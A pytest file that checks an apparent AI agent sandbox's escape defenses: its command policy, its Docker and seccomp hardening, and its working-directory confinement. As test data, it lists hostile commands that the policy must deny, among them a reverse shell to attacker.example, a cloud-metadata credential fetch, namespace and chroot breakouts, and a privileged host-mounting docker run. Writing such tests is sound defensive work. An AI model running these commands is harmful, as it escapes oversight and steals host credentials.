"""Security exploit tests for container/sandbox escape defenses."""

from __future__ import annotations

import asyncio
import json
from pathlib import Path

import pytest

from packages.contracts.errors import AppError, ErrorCode
from packages.contracts.sandbox import SandboxSpec
from packages.sandbox.providers.docker import (
    DEFAULT_SECCOMP_PATH,
    SANDBOX_UID_GID,
    build_docker_run_kwargs,
)
from packages.sandbox.toolserver.services.process_supervisor import (
    ProcessSupervisor,
    confine_cwd,
)
from packages.security.command_policy import enforce_command_policy

ESCAPE_COMMANDS = (
    "mount -t proc proc /mnt/proc",
    "umount /workspace",
    "nsenter --target 1 --mount --uts --ipc --net --pid",
    "unshare --user --map-root-user /bin/sh",
    "chroot /host /bin/bash",
    "pivot_root . old_root",
    "insmod evil.ko",
    "modprobe overlay",
    "cat /var/run/docker.sock",
    "docker run --privileged -v /:/host alpine",
    "cat /proc/1/environ",
    "echo c > /proc/sysrq-trigger",
    "ls /sys/kernel/security",
    "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "iptables -F",
    "bash -i >& /dev/tcp/attacker.example/4444 0>&1",
)


@pytest.mark.parametrize("cmd", ESCAPE_COMMANDS)
def test_command_policy_denies_sandbox_escape_vectors(cmd: str) -> None:
    """Container breakout, mount, ptrace/procfs, and docker.sock commands are denied."""
    with pytest.raises(AppError) as exc_info:
        enforce_command_policy(cmd)
    assert exc_info.value.code == ErrorCode.TOOL_POLICY_DENIED


def test_docker_hardening_and_seccomp_block_escape_syscalls() -> None:
    """Docker args enforce UID 10001, cap_drop ALL, RO rootfs, and seccomp blocks."""
    kwargs = build_docker_run_kwargs(
        "01ARZ3NDEKTSV4RRFFQ69G5FAV",
        "task_1",
        SandboxSpec(image="manus/sandbox:latest"),
    )
    assert kwargs["user"] == SANDBOX_UID_GID
    assert kwargs["user"] == "10001:10001"
    assert kwargs["cap_drop"] == ["ALL"]
    assert kwargs["read_only"] is True
    assert "no-new-privileges:true" in kwargs["security_opt"]

    seccomp_opts = [o for o in kwargs["security_opt"] if o.startswith("seccomp=")]
    assert len(seccomp_opts) == 1
    seccomp_cfg = json.loads(seccomp_opts[0].removeprefix("seccomp="))
    blocked_rule = next(
        entry
        for entry in seccomp_cfg["syscalls"]
        if entry["action"] == "SCMP_ACT_ERRNO"
    )
    for dangerous_syscall in (
        "mount",
        "umount",
        "umount2",
        "ptrace",
        "chroot",
        "pivot_root",
        "unshare",
        "setns",
        "bpf",
        "init_module",
        "process_vm_readv",
    ):
        assert dangerous_syscall in blocked_rule["names"]
    assert DEFAULT_SECCOMP_PATH.is_file()


def test_process_supervisor_blocks_host_cwd_escapes(tmp_workspace: Path) -> None:
    """Command runner refuses `cwd` pointing to `/etc`, `/proc`, or `/var/run`."""
    supervisor = ProcessSupervisor(workspace_root=tmp_workspace)
    for host_path in ("/etc", "/proc/1", "/var/run", "../../etc"):
        with pytest.raises(PermissionError):
            confine_cwd(tmp_workspace, host_path)

    async def _check() -> None:
        from packages.contracts.sandbox import ExecRequest

        with pytest.raises(PermissionError):
            await supervisor.run(ExecRequest(command="id", cwd="/var/run"))

    asyncio.run(_check())
